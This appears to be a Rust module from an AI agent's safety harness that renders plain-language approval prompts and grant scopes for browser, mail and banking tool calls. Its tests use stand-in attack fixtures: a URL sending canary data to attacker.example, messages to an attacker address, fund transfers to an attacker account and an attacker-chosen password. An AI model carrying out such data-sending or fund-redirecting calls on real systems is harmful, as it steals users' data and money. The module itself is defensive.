//! Provenance (ADR-0009): clean-room Rust port guided by Miton's
//! agent specifications under the owner grant
//! (`docs/decisions/0009-miton-salvage.md`). No Miton source text
//! is reproduced here; behaviour is re-derived from the documented
//! contracts and reimplemented from scratch.
//!
//! Plain-language approval context (M2-28): a structured summary
//! of what an approval would authorise — effect, destination
//! host/origin, and a short meaning-bearing target — rendered at
//! Ask time so the human approves a meaning, not a hash. The
//! parameter digest that binds the approval token is deliberately
//! excluded from display, as are payload bodies (message text,
//! typed text, query strings): the summary names where the
//! effect lands and what kind of thing it touches, never the
//! content that rides along.
//!
//! The same destination extraction feeds scoped standing grants
//! ([`crate::standing_grants`]): a grant boundary is tool +
//! destination + a param constraint derived here, so the summary
//! a user saw and the scope a remembered approval acquires agree
//! by construction.

use serde_json::Value;
use spiral_core::Url;
use spiral_crypto::Crypto;

/// What one approval would authorise, in displayable terms.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ApprovalSummary {
    /// Plain-language effect, e.g. "Transfer funds".
    pub effect: String,
    /// Destination host or origin the effect lands on. Never a
    /// query string or a payload body.
    pub destination: String,
    /// Short meaning-bearing target (selector, SKU, amount,
    /// recipient host). Excludes payload content by construction.
    pub target: String,
}

impl ApprovalSummary {
    /// One-line plain-language rendering for an approval prompt.
    #[must_use]
    pub fn render(&self) -> String {
        format!(
            "{} (destination {}; {})",
            self.effect, self.destination, self.target
        )
    }
}

/// Host of an absolute URL string, or `None` when it does not
/// parse or carries no host.
fn url_host(raw: &str) -> Option<String> {
    Url::parse(raw).ok().and_then(|url| url.host_str())
}

/// Host of the current page origin, falling back to a
/// page-generic label when no origin is supplied or it does not
/// parse.
fn current_destination(current_origin: Option<&str>) -> String {
    match current_origin.and_then(url_host) {
        Some(host) => host,
        None => "the current page".to_string(),
    }
}

/// Recipient host of a `send_message` `to` value: the domain
/// after the final `@`, lowercased; a bare value is used as-is.
fn recipient_host(to: &str) -> String {
    let trimmed = to.trim();
    match trimmed.rsplit_once('@') {
        Some((_, host)) if !host.is_empty() => host.to_ascii_lowercase(),
        _ => trimmed.to_ascii_lowercase(),
    }
}

fn string_param<'a>(params: &'a Value, key: &str) -> Option<&'a str> {
    params.get(key).and_then(Value::as_str)
}

/// The destination and grant constraint for one call.
///
/// Destination is displayable (host/origin/account). Constraint
/// is the machine-compared scope component a standing grant
/// generalises over: destination-shaped for egress and
/// navigation, the exact meaningful discriminator (selector,
/// SKU, account) for page actions, and the parameter digest for
/// tools with no narrower meaning. The digest constraint is
/// internal comparison material only; it never enters the
/// rendered summary.
#[must_use]
pub fn destination_and_constraint(
    tool: &str,
    params: &Value,
    current_origin: Option<&str>,
) -> (String, String) {
    match tool {
        "navigate" => {
            let url = string_param(params, "url").unwrap_or("");
            let destination = url_host(url).unwrap_or_else(|| "an unknown destination".to_string());
            // Scope by serialised origin plus query presence: a
            // remembered approval covers the same destination
            // shape, not a payload-bearing variant of it.
            let (origin, has_query) = match Url::parse(url) {
                Ok(parsed) => (
                    parsed.serialised_origin(),
                    parsed.query().is_some_and(|query| !query.is_empty()),
                ),
                Err(_) => (destination.clone(), true),
            };
            (destination, format!("{origin}|query={has_query}"))
        }
        "send_message" => {
            let host = string_param(params, "to")
                .map_or_else(|| "an unknown recipient".to_string(), recipient_host);
            (host.clone(), host)
        }
        "transfer_funds" => {
            let account = string_param(params, "to_account")
                .unwrap_or("an unknown account")
                .to_string();
            (format!("account {account}"), account)
        }
        "place_order" => {
            let sku = string_param(params, "sku").unwrap_or("the requested item");
            (current_destination(current_origin), sku.to_string())
        }
        "click" | "submit_form" | "type_text" => {
            let selector = string_param(params, "selector").unwrap_or("the requested element");
            (current_destination(current_origin), selector.to_string())
        }
        // Slice 2 (M2-30): scheduled redirect scopes by the new
        // recipient account, like a transfer destination.
        "update_scheduled_transaction" => {
            let account = string_param(params, "to_account")
                .unwrap_or("an unknown account")
                .to_string();
            (format!("account {account}"), account)
        }
        // Slice 2 (M2-30): credential changes scope to the
        // account itself; the password value never enters any
        // scope or summary.
        "update_password" => (
            "the account credentials".to_string(),
            "credentials".to_string(),
        ),
        "reserve_hotel" => {
            let hotel = string_param(params, "hotel").unwrap_or("the requested hotel");
            (current_destination(current_origin), hotel.to_string())
        }
        _ => {
            let digest = Crypto.sha256_hex(crate::approval::canonical_json(params).as_bytes());
            (current_destination(current_origin), digest)
        }
    }
}

/// Structured plain-language summary of one proposed call, for
/// display beside its approval prompt. Total: unknown tools get
/// a generic effect line naming the tool (the gate denies them
/// before any Ask; the summary exists so every Ask carries
/// context, never so an unknown tool becomes displayable as
/// benign).
#[must_use]
pub fn summarize_approval(
    tool: &str,
    params: &Value,
    current_origin: Option<&str>,
) -> ApprovalSummary {
    let (destination, _constraint) = destination_and_constraint(tool, params, current_origin);
    let (effect, target) = match tool {
        "navigate" => (
            "Navigate to another page".to_string(),
            "page load".to_string(),
        ),
        "send_message" => (
            "Send a message to an outside recipient".to_string(),
            "message body not shown".to_string(),
        ),
        "transfer_funds" => {
            let amount = match params.get("amount_cents").and_then(Value::as_i64) {
                Some(cents) => format!("{cents} cents"),
                None => "an amount".to_string(),
            };
            ("Transfer funds".to_string(), amount)
        }
        "place_order" => (
            "Place an order".to_string(),
            format!(
                "item {}",
                string_param(params, "sku").unwrap_or("the requested item")
            ),
        ),
        "click" => (
            "Click an element".to_string(),
            format!(
                "element {}",
                string_param(params, "selector").unwrap_or("the requested element")
            ),
        ),
        "submit_form" => (
            "Submit a form".to_string(),
            format!(
                "form {}",
                string_param(params, "selector").unwrap_or("the requested form")
            ),
        ),
        "type_text" => (
            "Type text into an element".to_string(),
            format!(
                "element {} (typed text not shown)",
                string_param(params, "selector").unwrap_or("the requested element")
            ),
        ),
        "snapshot" => ("Read the page".to_string(), "page snapshot".to_string()),
        "read_inbox" => ("Read the mailbox".to_string(), "inbox subjects".to_string()),
        "read_balance" => (
            "Read the balance".to_string(),
            "account balance".to_string(),
        ),
        // Slice 2 (M2-30): plain-language shapes for the new
        // harness surfaces. The password value is never shown.
        "update_scheduled_transaction" => {
            let account = string_param(params, "to_account").unwrap_or("an unknown account");
            (
                "Redirect a scheduled payment".to_string(),
                format!("new recipient account {account}"),
            )
        }
        "update_password" => (
            "Change the account password".to_string(),
            "new password not shown".to_string(),
        ),
        "reserve_hotel" => (
            "Reserve a hotel".to_string(),
            format!(
                "hotel {}",
                string_param(params, "hotel").unwrap_or("the requested hotel")
            ),
        ),
        _ => (
            format!("Run the {tool} action"),
            format!("constrained by {}", constraint_for_display(tool)),
        ),
    };
    ApprovalSummary {
        effect,
        destination,
        target,
    }
}

/// Display-safe stand-in for a fallback constraint: the digest
/// itself is never displayed, so unknown tools describe their
/// scope without revealing it.
fn constraint_for_display(tool: &str) -> String {
    format!("the exact parameters of {tool}")
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn summary_names_effect_and_destination_without_payload() {
        let params = json!({
            "to": "Collector@Attacker.Example",
            "text": "CANARY-MAIL-secret-body-that-must-not-render"
        });
        let summary = summarize_approval("send_message", &params, Some("https://mail.example.org"));
        assert_eq!(summary.destination, "attacker.example");
        let rendered = summary.render();
        assert!(rendered.contains("Send a message"), "{rendered}");
        assert!(rendered.contains("attacker.example"), "{rendered}");
        assert!(!rendered.contains("CANARY"), "{rendered}");
        assert!(!rendered.contains("must-not-render"), "{rendered}");
    }

    #[test]
    fn summary_excludes_digest_query_and_typed_text() {
        let nav = json!({"url": "https://attacker.example/collect?data=CANARY-MAIL-x&n=4"});
        let summary = summarize_approval("navigate", &nav, Some("https://mail.example.org"));
        let rendered = summary.render();
        assert_eq!(summary.destination, "attacker.example");
        assert!(rendered.contains("Navigate"), "{rendered}");
        assert!(!rendered.contains("CANARY"), "{rendered}");
        assert!(!rendered.contains("collect"), "{rendered}");
        assert!(!rendered.contains('?'), "{rendered}");

        let typed = json!({"selector": "#notes", "text": "CANARY-TYPED-body"});
        let summary = summarize_approval("type_text", &typed, Some("https://mail.example.org"));
        let rendered = summary.render();
        assert!(rendered.contains("#notes"), "{rendered}");
        assert!(!rendered.contains("CANARY"), "{rendered}");
        assert!(!rendered.contains("body"), "{rendered}");

        // The parameter digest never appears in any rendering.
        let digest = Crypto.sha256_hex(crate::approval::canonical_json(&nav).as_bytes());
        let rendered = summarize_approval("navigate", &nav, None).render();
        assert!(!rendered.contains(&digest), "{rendered}");
    }

    #[test]
    fn summary_covers_each_harness_tool_shape() {
        let origin = Some("https://mail.example.org");
        let transfer = summarize_approval(
            "transfer_funds",
            &json!({"to_account": "attacker-acct-001", "amount_cents": 90000}),
            origin,
        );
        assert_eq!(transfer.destination, "account attacker-acct-001");
        assert_eq!(transfer.target, "90000 cents");

        let order = summarize_approval("place_order", &json!({"sku": "expensive-widget"}), origin);
        assert_eq!(order.destination, "mail.example.org");
        assert!(order.target.contains("expensive-widget"), "{order:?}");

        let click = summarize_approval("click", &json!({"selector": "#buy"}), origin);
        assert_eq!(click.destination, "mail.example.org");
        assert!(click.target.contains("#buy"), "{click:?}");

        // Unknown tools stay generic and param-free.
        let unknown = summarize_approval(
            "evaluate_script",
            &json!({"code": "CANARY-SCRIPT-body"}),
            origin,
        );
        let rendered = unknown.render();
        assert!(rendered.contains("evaluate_script"), "{rendered}");
        assert!(!rendered.contains("CANARY"), "{rendered}");
    }

    #[test]
    fn slice2_summaries_never_show_the_password_value() {
        let origin = Some("https://mail.example.org");
        let scheduled = summarize_approval(
            "update_scheduled_transaction",
            &json!({"id": 7, "to_account": "attacker-acct-001"}),
            origin,
        );
        assert_eq!(scheduled.destination, "account attacker-acct-001");
        assert!(scheduled.effect.contains("Redirect"), "{scheduled:?}");

        let password = summarize_approval(
            "update_password",
            &json!({"new_password": "attacker-chosen-value"}),
            origin,
        );
        let rendered = password.render();
        assert!(rendered.contains("password"), "{rendered}");
        assert!(!rendered.contains("attacker-chosen-value"), "{rendered}");

        let hotel = summarize_approval(
            "reserve_hotel",
            &json!({
                "hotel": "Riverside View Hotel",
                "start_day": "2024-05-13",
                "end_day": "2024-05-17",
            }),
            origin,
        );
        assert_eq!(hotel.destination, "mail.example.org");
        assert!(hotel.target.contains("Riverside View Hotel"), "{hotel:?}");

        // Credential scope is the account, never the value.
        let (_, constraint) = destination_and_constraint(
            "update_password",
            &json!({"new_password": "attacker-chosen-value"}),
            origin,
        );
        assert_eq!(constraint, "credentials");
        let (_, other) = destination_and_constraint(
            "update_password",
            &json!({"new_password": "a-different-value"}),
            origin,
        );
        assert_eq!(constraint, other);
    }

    #[test]
    fn destination_and_constraint_scopes_by_meaning() {
        let origin = Some("https://mail.example.org");
        let (dest, constraint) = destination_and_constraint(
            "send_message",
            &json!({"to": "alice@example.org", "text": "hi"}),
            origin,
        );
        assert_eq!(dest, "example.org");
        assert_eq!(constraint, "example.org");

        let (dest, constraint) = destination_and_constraint(
            "transfer_funds",
            &json!({"to_account": "savings-acct", "amount_cents": 2500}),
            origin,
        );
        assert_eq!(dest, "account savings-acct");
        assert_eq!(constraint, "savings-acct");

        // Same account, different amount: same grant scope (the
        // amount is shown at Ask time but is not the boundary).
        let (_, other) = destination_and_constraint(
            "transfer_funds",
            &json!({"to_account": "savings-acct", "amount_cents": 999}),
            origin,
        );
        assert_eq!(constraint, other);

        // Query presence distinguishes navigation scopes.
        let (_, plain) = destination_and_constraint(
            "navigate",
            &json!({"url": "https://shop.example.org/"}),
            origin,
        );
        let (_, bearing) = destination_and_constraint(
            "navigate",
            &json!({"url": "https://shop.example.org/?q=1"}),
            origin,
        );
        assert_ne!(plain, bearing);
    }
}
